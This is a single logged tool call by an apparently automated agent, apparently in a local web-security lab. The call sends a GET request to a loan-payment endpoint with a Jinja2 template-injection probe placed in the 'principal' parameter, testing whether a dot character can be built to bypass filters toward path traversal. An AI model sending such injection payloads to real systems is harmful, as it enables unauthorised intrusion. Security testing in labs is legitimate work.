# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if 200+'1' then %c%46 works in Jinja2 set context (dot constructible); if 500 then %c format not supported by Jinja2 string operations; if 'not a number' then set worked but print output non-numeric meaning dot was printed","directly_call_identifier":"test_c_format_and_path_traversal","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","method":"GET","query-params":"principal={%print('%c' % 46)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

